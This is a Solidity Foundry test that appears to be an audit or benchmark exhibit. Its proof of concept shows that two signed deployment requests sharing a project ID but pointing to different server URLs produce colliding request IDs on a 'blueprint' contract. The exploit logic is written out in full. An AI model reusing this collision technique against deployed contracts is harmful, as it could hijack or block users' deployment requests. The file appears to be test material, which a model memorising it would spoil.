// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 pid = keccak256("collision-project");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://server1.example";
        string memory url2 = "https://server2.example";

        (bytes memory sig1, ) = generateSignature(pid, proposal, url1);
        (bytes memory sig2, ) = generateSignature(pid, proposal, url2);

        address relayer = address(0xBEEF);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url1, sig1);
        bool secondOk = _submitSecond(pid, proposal, url2, sig2, req1);
        vm.stopPrank();

        assertTrue(secondOk, "second signed request blocked; no collision");
    }

    function _submitSecond(
        bytes32 pid,
        string memory proposal,
        string memory url,
        bytes memory sig,
        bytes32 req1
    ) private returns (bool) {
        try blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig) returns (bytes32 req2) {
            assertEq(req1, req2, "request IDs did not collide");
            return true;
        } catch {
            return false;
        }
    }
}
